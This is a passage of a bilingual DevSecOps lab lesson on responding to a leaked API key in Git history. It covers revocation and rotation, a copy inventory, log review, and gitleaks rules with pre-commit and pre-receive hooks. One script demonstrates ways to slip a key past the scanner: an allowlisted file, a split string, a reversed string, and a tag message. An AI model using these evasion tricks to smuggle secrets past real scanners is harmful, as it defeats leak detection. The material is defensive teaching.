14:14:01  khoá 03435d29dcff: đã thu hồi từ trước
14:14:01  thử: khoá cũ 401, khoá mới 200
14:14:01  hồ sơ: evidence/su-co.json (4 chỗ còn bản sao, 1 nguồn lạ)</div>
<p>Four places still hold copies, not five: <code>.env</code> already carries the new key. The log shows that <code>198.51.100.77</code> called successfully, so the story does not end at rotation: someone must check whether that address sent fake readings or read anything. (Addresses in this lab come from ranges reserved for documentation, not real machines.)</p>
<p>A real project has one more step the lab lacks: the running application must be recreated to pick up the new variable. With Docker Compose, <code>docker compose restart</code> does not apply environment changes; see lesson 2.5.</p>
<h4>What this door still lets through</h4>
<p><code>06-gioi-han.mjs</code> tries four things that get around the reference hooks, plus one control. The first case tries both <code>pre-commit</code> and <code>pre-receive</code>; the rest try the server only.</p>
<pre><code class="language-javascript">// Four things the REFERENCE gate still lets through. All keys are fake, built at run time.
import fs from 'node:fs';
import path from 'node:path';
import { buildLab, git, sh, write } from './01-dung-lab.mjs';
import { newKey } from './nha-cung-cap.mjs';

const s = buildLab('tmp/dso26-gioi-han');
const hooks = path.join(s.server, 'hooks');
for (const f of ['pre-receive', 'gitleaks.toml']) fs.copyFileSync(path.join('loi-giai', f), path.join(hooks, f));
fs.chmodSync(path.join(hooks, 'pre-receive'), 0o755);

const result = (label, ref) =&gt; {
  const ok = sh(s.repo, 'git', ['push', '-q', 'origin', ref]).status === 0;
  console.log(&#96;&#36;{ok ? 'ĐẨY ĐƯỢC' : 'BỊ CHẶN '}  &#36;{label}&#96;);
};
const commit = (file, text) =&gt; {
  write(path.join(s.repo, file), text);
  git(s.repo, 'add', '-A');
  git(s.repo, 'commit', '-qm', 'thu');
};

// the reference pre-commit is installed for the first case only
const local = path.join(s.repo, '.git', 'hooks');
for (const f of ['pre-commit', 'gitleaks.toml']) fs.copyFileSync(path.join('loi-giai', f), path.join(local, f));
fs.chmodSync(path.join(local, 'pre-commit'), 0o755);
write(path.join(s.repo, 'package-lock.json'), &#96;{ "note": "&#36;{newKey()}" }&#92;n&#96;);
git(s.repo, 'add', '-A');
const committed = sh(s.repo, 'git', ['commit', '-qm', 'thu']).status === 0;
console.log(&#96;&#36;{committed ? 'COMMIT ĐƯỢC' : 'BỊ CHẶN '}  khoá trong package-lock.json (pre-commit)&#96;);
result('khoá trong package-lock.json (pre-receive)', 'main');
fs.rmSync(path.join(local, 'pre-commit'));

const k = newKey();
commit('src/a.js', &#96;export const k = '&#36;{k.slice(0, 18)}' + '&#36;{k.slice(18)}';&#92;n&#96;);
result('khoá cắt làm hai chuỗi', 'main');
commit('src/b.js', &#96;export const k = '&#36;{[...newKey()].reverse().join('')}';&#92;n&#96;);
result('khoá viết ngược', 'main');
git(s.repo, 'tag', '-a', 'v0.1', '-m', &#96;release &#36;{newKey()}&#96;);
result('khoá trong lời nhắn của tag', 'v0.1');
commit('src/c.js', &#96;export const k = '&#36;{newKey()}';&#92;n&#96;);
result('đối chứng: khoá viết liền', 'main');</code></pre>
<pre><code class="language-bash">node 06-gioi-han.mjs</code></pre>
<div class="out">COMMIT ĐƯỢC  khoá trong package-lock.json (pre-commit)
ĐẨY ĐƯỢC  khoá trong package-lock.json (pre-receive)
ĐẨY ĐƯỢC  khoá cắt làm hai chuỗi
ĐẨY ĐƯỢC  khoá viết ngược
ĐẨY ĐƯỢC  khoá trong lời nhắn của tag
BỊ CHẶN   đối chứng: khoá viết liền</div>
<div class="callout warn"><p>Passing 20/20 means these twenty situations are handled, not that the pipeline is safe. Pattern rules do not see a split or reversed key; this hook does not read tag messages. A bigger hole: with <code>useDefault = true</code>, the default path allowlist (for example <code>package-lock.json</code>, <code>node_modules/</code>) lets a key stored there pass both <code>pre-commit</code> and <code>pre-receive</code>, as <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">lesson 2.2</a> measured. The solution’s inventory also matches the exact string, so a base64 copy or an archive slips by, and it ignores changes that appear only in a merge commit. The last line of defence is always a key that is short-lived and revocable.</p></div>
<p>Finally, check the four hooks with ShellCheck (a linter for shell scripts). <code>07-kiem.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Lint the hooks with real shellcheck
set -eu
cd "$(dirname "$0")"
shellcheck loi-giai/pre-commit loi-giai/pre-receive khoi-dau/pre-commit khoi-dau/pre-receive
echo "shellcheck: 4 hook sạch"</code></pre>
<pre><code class="language-bash">chmod +x 07-kiem.sh &amp;&amp; ./07-kiem.sh</code></pre>
<div class="out">shellcheck: 4 hook sạch</div>
<p>ShellCheck is silent even about the starter hooks. It checks how the shell is written, not whether your hook blocks what it should. Only a behaviour test like the grader answers that.</p>
<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><p>Do this after reading the solution: break one safeguard at a time to learn which case it holds up.</p><ol>
<li>Copy the solution: <code>mkdir -p pha &amp;&amp; cp loi-giai/* pha/</code>.</li>
<li>In <code>pha/pre-receive</code>, remove the flag <code>--ignore-gitleaks-allow</code>. Guess which case turns red, then run <code>node 03-cham.mjs pha</code>. Put the flag back.</li>
<li>In <code>pha/ung-cuu.mjs</code>, change <code>'rev-list', '--all'</code> into <code>'rev-list', 'HEAD'</code>. Guess, run, explain what was missed. Restore it.</li>
<li>In <code>pha/gitleaks.toml</code>, delete the line <code>entropy = 2.5</code>. Guess, then run.</li>
</ol><p><strong>Done when:</strong> step 2 turns only K15 red, step 3 only K06, step 4 only K16 (with no other changes each run prints <code>KẾT QUẢ: 19/20</code>), and you can give the reason before looking at the code.</p></div>
<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Incident response</span><span class="v">What you do after something has happened, in a fixed order.</span></div>
<div class="kv"><span class="k">Revoke / rotate</span><span class="v">Make the old key invalid / replace it with a new one.</span></div>
<div class="kv"><span class="k">Fingerprint</span><span class="v">A shortened hash that names a key without revealing it.</span></div>
<div class="kv"><span class="k">Idempotent</span><span class="v">Running once or many times ends in the same state.</span></div>
<div class="kv"><span class="k">pre-receive hook</span><span class="v">A script on the Git server; a non-zero exit refuses the whole push.</span></div>
<div class="kv"><span class="k">Bare repository</span><span class="v">A Git repo with no checked-out files, typically used as a server.</span></div>
<div class="kv"><span class="k">Fail closed</span><span class="v">If you cannot check, do not let it through.</span></div>
</div>
<h3>📌 Summary</h3>
<ul>
<li>Revocation comes first; deleting a file or rewriting history does not stop a key opening the door.</li>
<li>A response script must read state before acting, so that rerunning is safe.</li>
<li>Copies live beyond current files: history, messages, branches on the server, CI logs.</li>
<li>A scanner sees only the shapes it was taught; each home-grown key shape needs a rule and a bait.</li>
<li>A local hook warns early, only the server-side door cannot be switched off; both must close when broken.</li>
<li>Write down what is still open. Lesson <a href="/courses/devsecops/learn?lessonSlug=dso-2-7-quiz">2.7</a> quizzes the whole chapter.</li>
</ul>
<a class="link-card" href="https://git-scm.com/docs/githooks" target="_blank" rel="noopener">
  <span class="lc-ico">🪝</span>
  <span class="lc-body"><span class="lc-title">Git — githooks</span><span class="lc-sub">pre-commit and pre-receive: when they run, what arrives on stdin, what the exit code means.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">gitleaks — README</span><span class="lc-sub">Custom rules, entropy, allow-lists, and the git, dir and stdin commands.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Removing sensitive data</span><span class="lc-sub">Why revocation comes first, and where old commits remain after a history rewrite.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">OWASP — Secrets Management Cheat Sheet</span><span class="lc-sub">The secret life cycle: issuing, rotation, revocation, logging, incident handling.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.6 · 🧪 Lab 2 + 🛠 Mốc dự án 2</span>
<h2>Một vụ lộ khoá chỉ khép lại khi khoá cũ chết và cửa đã chặn</h2>
<p class="lead">Bạn nhận một cảnh báo: khoá nạp dữ liệu cảm biến của LabFlow nằm trong lịch sử Git. Bạn viết script ứng cứu, quy tắc quét và hai hook chặn, rồi để máy chấm thử qua hai mươi tình huống. Cuối lab, bạn áp đúng bộ đó vào dự án của mình.</p>
<p>Dành một buổi tối dài hoặc hai buổi ngắn. Cần Node.js 22 trở lên, Git 2.32 trở lên, gitleaks và ShellCheck, cài như ở <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">bài dựng lab 0.1</a>. Dùng macOS, Linux hoặc WSL (Linux chạy trong Windows), vì lab dùng quyền tệp kiểu Unix và một công cụ giả viết bằng shell. Không cần gói npm nào. Các ô kết quả là output của máy soạn (macOS arm64, Node 26.8.1, Git 2.51.1, gitleaks 8.30.1, shellcheck 0.11.0). Mã vân tay, mã commit và giờ trên máy bạn sẽ khác.</p>
<h3>Bối cảnh: “xoá rồi mà”</h3>
<p>Câu chuyện này là giả định. Chiều thứ Sáu, một bạn trong nhóm SWP391 nhắn: “Hôm trước em có dán khoá cảm biến vào <code>scripts/ping.sh</code>, em xoá ở commit sau rồi, chắc không sao.” Khoá đó (<code>DEVICE_INGEST_KEY</code>) cho phép gửi số đo vào hệ thống nhân danh thiết bị thật. Mentor (người hướng dẫn) giao cho bạn: “Đừng tin chữ <em>xoá rồi</em>. Làm cho khoá đó vô dụng, cho anh biết nó còn nằm ở đâu, có ai lạ dùng chưa, và làm sao lần sau nó không lọt được nữa.”</p>
<p>Hãy nghĩ tới chuyện rơi chìa khoá phòng trọ. Xoá tấm ảnh chụp chìa khoá bạn lỡ đăng lên nhóm chat không làm cái chìa hết mở được cửa. Việc đầu tiên là <strong>thay ổ khoá</strong>. Sau đó mới đi hỏi ai đã chụp màn hình, xem đồ đạc có bị động vào không, và tập thói quen không chụp chìa khoá nữa.</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3 — gỡ bí mật khỏi lịch sử</a>, <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-5-xoay-bi-mat">Deploy VPS 4.5 — xoay bí mật</a> và <a href="/courses/git/learn?lessonSlug=git-12-1-hooks">Git 12.1 — hook</a>: bí mật đã vào lịch sử là đã lộ; xoay khoá là cấp khoá mới và bỏ khoá cũ; hook là script Git tự chạy ở một thời điểm. Lab này không dạy lại ba việc đó. Nó nối chúng thành một chuỗi có máy chấm.</p></div>
<p>Chương 2 đã đưa cho bạn những gì, và tối nay dùng ở đâu:</p>
<table><thead><tr><th>Bài</th><th>Ý chính</th><th>Dùng trong lab</th></tr></thead><tbody>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-1-neu-da-hoc">2.1</a></td><td>Một bí mật để lại bản sao ở nhiều chỗ; máy quét có điểm mù</td><td>Kiểm kê bản sao; mục giới hạn</td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">2.2</a></td><td>Quy tắc riêng; hook bỏ qua được; máy quét hỏng thì chặn</td><td><code>gitleaks.toml</code>, <code>pre-commit</code></td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">2.3</a></td><td>Nhánh khác, lời nhắn commit là nơi hay bị bỏ sót</td><td>Kiểm kê trên mọi ref (tên trỏ tới commit)</td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">2.4</a></td><td>Chặn ở máy nhận thì người đẩy không tự tắt được</td><td><code>pre-receive</code></td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">2.5</a></td><td>Thu hồi trước; đọc nhật ký; ghi hồ sơ không chứa khoá</td><td><code>ung-cuu.mjs</code></td></tr>
</tbody></table>
<h3>Bản đồ hiện trường: khoá đang nằm ở đâu</h3>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Commit cũ của <code>scripts/ping.sh</code></div><div class="lz-nsub">Tệp hiện tại đã sạch, lịch sử thì không.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Lời nhắn của một commit</div><div class="lz-nsub">Không nằm trong tệp nào cả.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Nhánh <code>spike/iot</code></div><div class="lz-nsub">Đã xoá ở máy, vẫn còn trên máy chủ.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Một tệp log của CI</div><div class="lz-nsub">Nằm ngoài Git hoàn toàn. CI (tích hợp liên tục) là máy tự chạy kiểm thử mỗi lần đẩy mã.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle"><code>.env</code> đang chạy</div><div class="lz-nsub">Bản sao hợp lệ duy nhất; sau khi xoay phải mang khoá mới.</div></div></div>
</div>
<p>Việc tối nay đi theo thứ tự này. Bốn bước đầu là <strong>ứng cứu</strong> (incident response: xử lý khi chuyện đã xảy ra), hai bước sau là phòng ngừa.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Thu hồi</span><span class="lz-d">Khoá cũ bị nhà cấp từ chối.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Cấp mới</span><span class="lz-d">Ghi vào <code>.env</code>, thử 200 và 401.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Điều tra</span><span class="lz-d">Nhật ký sử dụng và các bản sao còn lại.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Ghi hồ sơ</span><span class="lz-d">Dấu vân tay, không phải khoá.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Dạy máy quét</span><span class="lz-d">Một quy tắc cho đúng dạng khoá này.</span></div>
<div class="lz-step"><span class="lz-k">Bước 6</span><span class="lz-t">Dựng cửa</span><span class="lz-d">Ở máy mình và ở máy chủ.</span></div>
</div>
<p><strong>Fingerprint</strong> (dấu vân tay) trong lab là 12 ký tự đầu của SHA-256 của khoá. SHA-256 là phép băm một chiều: cùng đầu vào cho cùng đầu ra, và từ đầu ra không tính ngược lại được. Nhờ vậy bạn nói được “khoá nào” trong chat hay báo cáo mà không phải dán khoá. Cách này dùng được vì khoá là chuỗi ngẫu nhiên dài; với mật khẩu người tự đặt thì bản băm có thể bị đoán thử, đừng đem công bố.</p>
<h3>Đề bài và yêu cầu</h3>
<ol>
<li><strong>Thu hồi trước.</strong> Thao tác đầu tiên làm thay đổi nhà cấp khoá phải là thu hồi đúng khoá đã lộ. Cái giá: thiết bị và ứng dụng thật đang dùng khoá này sẽ nhận 401 cho tới khi được nạp khoá mới, nên cấp xong phải cập nhật <em>cả thiết bị</em>, không chỉ tệp <code>.env</code> của máy chủ. Lab vẫn chọn thu hồi trước (thay vì chồng hai khoá, xem <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>) vì khoá này cho phép người lạ ghi dữ liệu giả.</li>
<li><strong>Cấp khoá mới</strong> vào <code>labflow/.env</code>, giữ nguyên các dòng khác, quyền tệp 600 (chỉ chủ đọc và ghi). Thử: khoá cũ bị 401 (mã HTTP “không được xác thực”), khoá mới được 200.</li>
<li><strong>Không rải thêm bản sao:</strong> không in khoá nào ra màn hình, không ghi khoá nào vào <code>evidence/</code>.</li>
<li><strong>Kiểm kê</strong> mọi chỗ <em>vẫn còn</em> khoá cũ sau khi xoay, trên mọi ref và cả ngoài Git.</li>
<li><strong>Đọc nhật ký</strong> và chỉ ra địa chỉ lạ đã dùng khoá thành công.</li>
<li><strong>Chịu được hỏng hóc:</strong> thu hồi lỗi thì thoát mã khác 0 và chưa đổi gì; lỗi giữa chừng thì chạy lại là xong; chạy lại không đẻ thêm khoá. Tính chất “chạy nhiều lần cho cùng kết quả” gọi là <strong>idempotent</strong>.</li>
<li><strong>Không viết lại lịch sử</strong> trong script ứng cứu. Việc đó cần báo cả nhóm trước.</li>
<li><strong>Chặn lần sau</strong> bằng <code>gitleaks.toml</code>, <code>pre-commit</code> và <code>pre-receive</code>. <code>pre-receive</code> là hook chạy ở máy chủ Git, trước khi nó nhận các commit được đẩy lên. Máy quét hỏng thì phải chặn, kể cả khi nó hỏng mà vẫn thoát mã 0.</li>
</ol>
<p>Máy chấm chỉ biết bài của bạn qua “hợp đồng” sau, nên giữ đúng tên. Exit code (mã thoát) là con số chương trình trả về khi kết thúc: 0 là ổn, khác 0 là có vấn đề.</p>
<pre><code class="language-text">&lt;thư-mục-bài&gt;/ung-cuu.mjs     node ung-cuu.mjs &lt;thư-mục-lab&gt;
&lt;thư-mục-bài&gt;/gitleaks.toml   chép vào cạnh cả hai hook
&lt;thư-mục-bài&gt;/pre-commit      chạy ở labflow/.git/hooks/
&lt;thư-mục-bài&gt;/pre-receive     chạy ở server.git/hooks/

&lt;thư-mục-lab&gt;/evidence/su-co.json
{ "secret": "...", "fingerprint": "...", "revokedAt": "...",
  "places": ["history:&lt;đường-dẫn&gt;", "message:&lt;7 ký tự đầu của commit&gt;", "disk:&lt;đường-dẫn trong thư mục lab&gt;"],
  "unknownSources": ["&lt;địa chỉ IP&gt;"], "notDone": ["..."] }</code></pre>
<h3>Mã khởi đầu 1: nhà cấp khoá và hiện trường</h3>
<p>Tạo thư mục và gõ (hoặc chép) đúng tên tệp. Thư mục <code>loi-giai/</code> cứ để trống tới cuối. Bạn làm bài trong <code>cua-toi/</code>.</p>
<pre><code class="language-bash">mkdir -p dso26/khoi-dau dso26/cua-toi dso26/loi-giai
cd dso26</code></pre>
<p><code>nha-cung-cap.mjs</code> đóng vai nơi cấp khoá. Đây là <strong>mô phỏng</strong>: một tệp JSON thay cho dịch vụ thật. Nó giữ đúng ba hành vi bạn cần (cấp, thu hồi, ghi nhật ký lượt gọi) và bỏ qua mọi thứ khác như mạng, phân quyền hay thời gian lan truyền.</p>
<pre><code class="language-javascript">// MÔ PHỎNG "nhà cấp khoá thiết bị" của LabFlow bằng một tệp JSON. Chỉ lưu dấu vân tay, không lưu khoá.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';

export const fingerprint = (key) =&gt; crypto.createHash('sha256').update(key).digest('hex').slice(0, 12);
export const newKey = () =&gt; 'lfd_' + crypto.randomBytes(16).toString('hex');

export function provider(lab) {
  const file = path.join(lab, 'provider', 'state.json');
  const read = () =&gt; JSON.parse(fs.readFileSync(file, 'utf8'));
  const write = (s) =&gt; fs.writeFileSync(file, JSON.stringify(s, null, 1));
  // LAB_FAIL=revoke hoặc issue: giả lập nhà cung cấp đang hỏng đúng thao tác đó
  const maybeFail = (op) =&gt; { if (process.env.LAB_FAIL === op) throw new Error(&#96;provider: &#36;{op} failed (503)&#96;); };
  const event = (s, type, fp) =&gt; s.events.push({ type, fp, at: new Date().toISOString() });
  return {
    status: (fp) =&gt; read().keys[fp] ?? 'unknown',
    call(key, ip) {                       // một lời gọi API bằng khoá: được ghi vào nhật ký
      const s = read();
      const fp = fingerprint(key);
      const code = s.keys[fp] === 'active' ? 200 : 401;
      s.log.push({ at: new Date().toISOString(), ip, fp, code });
      write(s);
      return code;
    },
    revoke(fp) { maybeFail('revoke'); const s = read(); s.keys[fp] = 'revoked'; event(s, 'revoke', fp); write(s); },
    issue() {
      maybeFail('issue');
      const s = read(); const key = newKey();
      s.keys[fingerprint(key)] = 'active'; event(s, 'issue', fingerprint(key)); write(s);
      return key;
    },
    log: () =&gt; read().log,
    events: () =&gt; read().events,
  };
}</code></pre>
<p><code>01-dung-lab.mjs</code> dựng một kho làm việc <code>labflow</code>, một “máy chủ” Git trần <code>server.git</code> (bare repository: kho chỉ có dữ liệu Git, không có tệp mở ra), một log CI và nhật ký của nhà cấp. Khoá được sinh ngẫu nhiên mỗi lần, nên trong tệp mã không có chuỗi nào giống khoá thật.</p>
<pre><code class="language-javascript">// Dựng hiện trường GIẢ của một vụ lộ khoá. Cách dùng: node 01-dung-lab.mjs [thư-mục-lab]
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fingerprint, newKey } from './nha-cung-cap.mjs';

// Không đọc cấu hình git của máy bạn, để máy nào cũng ra kết quả giống nhau
export const env = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
export const sh = (cwd, cmd, args, extra = {}) =&gt; spawnSync(cmd, args, { cwd, env: { ...env, ...extra }, encoding: 'utf8' });
export const git = (cwd, ...args) =&gt; {
  const r = sh(cwd, 'git', args);
  if (r.status !== 0) throw new Error(&#96;git &#36;{args[0]}: &#36;{r.stderr}&#96;);
  return r.stdout.trim();
};
export const write = (file, text) =&gt; { fs.mkdirSync(path.dirname(file), { recursive: true }); fs.writeFileSync(file, text); };

export function buildLab(dir) {
  const lab = path.resolve(dir);
  // Chỉ xoá thư mục do chính script này tạo ra (có tệp đánh dấu)
  if (fs.existsSync(lab) &amp;&amp; !fs.existsSync(path.join(lab, '.dso26'))) throw new Error(&#96;&#36;{lab} không phải thư mục lab, không xoá&#96;);
  fs.rmSync(lab, { recursive: true, force: true });
  write(path.join(lab, '.dso26'), '');
  const repo = path.join(lab, 'labflow');
  const server = path.join(lab, 'server.git');
  fs.mkdirSync(repo);
  git(lab, 'init', '-q', '--bare', '-b', 'main', server);
  git(repo, 'init', '-q', '-b', 'main');
  git(repo, 'remote', 'add', 'origin', server);
  const put = (f, text) =&gt; write(path.join(repo, f), text);
  const commit = (msg) =&gt; { git(repo, 'add', '-A'); git(repo, 'commit', '-qm', msg); return git(repo, 'rev-parse', 'HEAD'); };

  const key = newKey();                  // khoá GIẢ, sinh mới mỗi lần
  put('.gitignore', '.env*&#92;n');           // cả .env.tmp mà script ứng cứu có thể bỏ lại
  put('src/ingest.js', 'export const key = process.env.DEVICE_INGEST_KEY;&#92;n');
  commit('labflow: nhan du lieu cam bien');
  put('scripts/ping.sh', &#96;#!/usr/bin/env bash&#92;nexec node scripts/simulate.js &#36;{key}&#92;n&#96;);
  const leaked = commit('script gia lap cam bien');
  put('scripts/ping.sh', '#!/usr/bin/env bash&#92;nexec node scripts/simulate.js "$DEVICE_INGEST_KEY"&#92;n');
  commit('doc khoa tu bien moi truong');
  put('docs/sensor.md', 'Cam bien phong A: doc nhiet do moi phut.&#92;n');
  commit(&#96;ghi chu: thu bang &#36;{key}&#96;);
  git(repo, 'switch', '-q', '-c', 'spike/iot');
  put('docs/note.md', &#96;Thiet bi mau dung &#36;{key}&#92;n&#96;);
  commit('thu thiet bi mau');
  git(repo, 'push', '-q', 'origin', 'main', 'spike/iot');
  git(repo, 'switch', '-q', 'main');
  git(repo, 'branch', '-q', '-D', 'spike/iot');   // nhánh chỉ còn trên máy chủ

  fs.writeFileSync(path.join(repo, '.env'), &#96;PORT=4000&#92;nDEVICE_INGEST_KEY=&#36;{key}&#92;nLOG_LEVEL=info&#92;n&#96;, { mode: 0o600 });
  write(path.join(lab, 'ci-logs', 'run-42.txt'), &#96;+ node scripts/simulate.js &#36;{key}&#92;nsent 3 readings&#92;n&#96;);
  const fp = fingerprint(key);
  const row = (at, ip) =&gt; ({ at, ip, fp, code: 200 });
  write(path.join(lab, 'provider', 'state.json'), JSON.stringify({
    keys: { [fp]: 'active' }, events: [],
    log: [row('2026-12-01T02:10:00Z', '203.0.113.10'), row('2026-12-03T18:41:00Z', '198.51.100.77'),
      row('2026-12-04T02:10:00Z', '203.0.113.10')],
  }, null, 1));
  // "Cảnh báo" bạn nhận được: chỉ chỗ, không chép giá trị
  write(path.join(lab, 'canh-bao.json'), JSON.stringify({
    secret: 'DEVICE_INGEST_KEY', commit: leaked, path: 'scripts/ping.sh', knownSources: ['203.0.113.10'],
  }, null, 1));
  return { lab, repo, server, key, fp, leaked };
}

if (process.argv[1] &amp;&amp; fs.realpathSync(process.argv[1]) === import.meta.filename) {
  const { lab, repo } = buildLab(process.argv[2] ?? 'tmp/dso26-lab');
  console.log(&#96;đã dựng &#36;{path.relative(process.cwd(), lab)}&#96;);
  console.log(&#96;commit trên mọi nhánh: &#36;{git(repo, 'rev-list', '--all', '--count')}&#96;);
  console.log(&#96;nhánh ở máy: &#36;{git(repo, 'branch', '--format=%(refname:short)')}&#96;);
  console.log(&#96;nhánh nhớ từ máy chủ: &#36;{git(repo, 'branch', '-r', '--format=%(refname:short)').split('&#92;n').join(', ')}&#96;);
}</code></pre>
<pre><code class="language-bash">node 01-dung-lab.mjs</code></pre>
<div class="out">đã dựng tmp/dso26-lab
commit trên mọi nhánh: 5
nhánh ở máy: main
nhánh nhớ từ máy chủ: origin/main, origin/spike/iot</div>
<div class="callout warn"><p><strong>An toàn.</strong> Mọi thứ là giả và nằm dưới <code>tmp/</code>. Script chỉ xoá thư mục có tệp đánh dấu <code>.dso26</code> do chính nó tạo. Đừng bao giờ bỏ khoá thật vào lab, kể cả để “thử cho giống”.</p></div>
<h3>Đường nền: máy quét mặc định thấy gì</h3>
<p><strong>Baseline</strong> (đường nền) là số đo trước khi sửa gì. <code>02-do-nen.mjs</code> chạy gitleaks thật hai kiểu: đọc lịch sử (<code>git</code>) và đọc tệp trên đĩa (<code>dir</code>).</p>
<pre><code class="language-javascript">// Đường nền: quét hiện trường bằng gitleaks THẬT với quy tắc mặc định, CHƯA sửa gì.
import path from 'node:path';
import { sh } from './01-dung-lab.mjs';

const lab = path.resolve(process.argv[2] ?? 'tmp/dso26-lab');
const scan = (label, args) =&gt; {
  const r = sh(lab, 'gitleaks', [...args, '--redact', '--no-banner', '--log-level', 'error',
    '--exit-code', '7', '--report-format', 'json', '--report-path', '-']);
  if (![0, 7].includes(r.status)) throw new Error(&#96;gitleaks exit &#36;{r.status}: &#36;{r.stderr}&#96;);
  const found = JSON.parse(r.stdout).map((f) =&gt; &#96;&#36;{f.File}:&#36;{f.StartLine} &#36;{f.RuleID}&#96;);
  console.log(&#96;&#36;{label.padEnd(30)}: &#36;{found.length} phát hiện &#36;{found.join(', ')}&#96;);
};
scan('gitleaks git (mọi commit)', ['git', 'labflow']);
scan('gitleaks dir (tệp trên đĩa)', ['dir', '.']);</code></pre>
<pre><code class="language-bash">node 02-do-nen.mjs</code></pre>
<div class="out">gitleaks git (mọi commit)     : 0 phát hiện
gitleaks dir (tệp trên đĩa)   : 1 phát hiện labflow/.env:2 generic-api-key</div>
<p>Khoá đang nằm trong lịch sử, trong lời nhắn commit, trên một nhánh khác và trong log CI. Vậy mà lượt quét lịch sử báo <strong>0</strong>. Lượt quét đĩa chỉ thấy <code>.env</code>, vì ở đó khoá đứng ngay sau một tên biến có chữ <code>KEY</code> nên quy tắc chung <code>generic-api-key</code> bắt được. Ở các chỗ khác nó là một chuỗi trơn, và gitleaks chưa được dạy dạng <code>lfd_…</code> của riêng LabFlow.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “quét ra 0 phát hiện” bị đọc thành “sạch”.</strong> Số 0 chỉ nói rằng không quy tắc nào khớp trong phạm vi đã quét. Trước khi tin một máy quét, hãy cài một mồi thử đúng dạng khoá của bạn và xem nó có kêu không, giống bấm nút thử trên đầu báo khói.</p></div>
<h3>Mã khởi đầu 2: phản xạ “xoá là xong”</h3>
<p>Bốn tệp trong <code>khoi-dau/</code> là cách làm trông hợp lý mà sai. Đọc trước, đoán xem mỗi tệp hở ở đâu, rồi mới chạy.</p>
<p><code>khoi-dau/ung-cuu.mjs</code>:</p>
<pre><code class="language-javascript">// Ứng cứu KHỞI ĐẦU: phản xạ hay gặp nhất. Cách dùng: node ung-cuu.mjs &lt;thư-mục-lab&gt;
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const lab = path.resolve(process.argv[2]);
const repo = path.join(lab, 'labflow');
const alert = JSON.parse(fs.readFileSync(path.join(lab, 'canh-bao.json'), 'utf8'));

fs.rmSync(path.join(repo, alert.path), { force: true });   // "xoá chỗ lộ"
execFileSync('git', ['-C', repo, 'add', '-A']);
execFileSync('git', ['-C', repo, 'commit', '-qm', 'remove key']);
console.log('Đã xử lý xong sự cố.');</code></pre>
<p><code>khoi-dau/gitleaks.toml</code>:</p>
<pre><code class="language-text">[extend]
useDefault = true</code></pre>
<p><code>khoi-dau/pre-commit</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Hook KHỞI ĐẦU ở máy lập trình viên
gitleaks git --pre-commit --staged --no-banner --log-level error || true</code></pre>
<p><code>khoi-dau/pre-receive</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Hook KHỞI ĐẦU ở máy chủ Git
gitleaks git . --no-banner --log-level error</code></pre>
<pre><code class="language-bash">node 01-dung-lab.mjs
node khoi-dau/ung-cuu.mjs tmp/dso26-lab
cp khoi-dau/* cua-toi/
# chạy dòng dưới sau khi đã lưu 03-cham.mjs (mục "Máy chấm")
node 03-cham.mjs cua-toi</code></pre>
<div class="out">Đã xử lý xong sự cố.</div>
